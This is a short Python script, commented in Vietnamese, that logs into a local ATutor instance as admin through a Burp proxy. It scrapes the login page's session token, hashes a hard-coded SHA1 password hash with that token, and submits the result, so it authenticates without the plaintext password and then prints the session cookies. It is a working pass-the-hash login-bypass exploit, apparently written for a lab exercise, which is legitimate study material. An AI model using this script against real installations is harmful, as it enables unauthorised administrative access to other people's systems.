import hashlib
import re
import httpx

PROXY = "http://127.0.0.1:8080"   # Burp Suite proxy
TARGET = "http://127.0.0.1:8009"

def sha1(s):
    return hashlib.sha1(s.encode()).hexdigest()

# Dùng Client để giữ cookie + gắn proxy
client = httpx.Client(
    proxy=PROXY,
    verify=False,          # tắt SSL verify (Burp dùng cert tự ký)
    follow_redirects=True, # tự động follow redirect
    timeout=30,
)

# 1. GET login page để lấy token
res = client.get(f"{TARGET}/login.php")
token = re.search(
    r'hex_sha1\(hex_sha1\(document\.form\.form_password\.value\) \+ "([a-f0-9]+)"\)',
    res.text
).group(1)
print(f"[*] Token: {token}")

# 2. Tính hash
hash_password = "f865b53623b121fd34ee5426c792e5c33af8c227"
form_password_hidden = sha1(hash_password + token)
print(f"[*] form_password_hidden: {form_password_hidden}")

# 3. POST login (client tự gửi cookie ATutorID đã nhận ở bước 1)
res = client.post(
    f"{TARGET}/login.php",
    data={
        "form_login_action": "true",
        "form_course_id": "0",
        "form_password_hidden": form_password_hidden,
        "p": "",
        "form_login": "admin",
        "form_password": "",
        "submit": "Login",
    },
)

print(res.status_code, "Logged in!" if "Invalid" not in res.text else "Failed")
for c in client.cookies.jar:
    print(c.name, "=", c.value, "domain=", c.domain, "path=", c.path)
    
    
    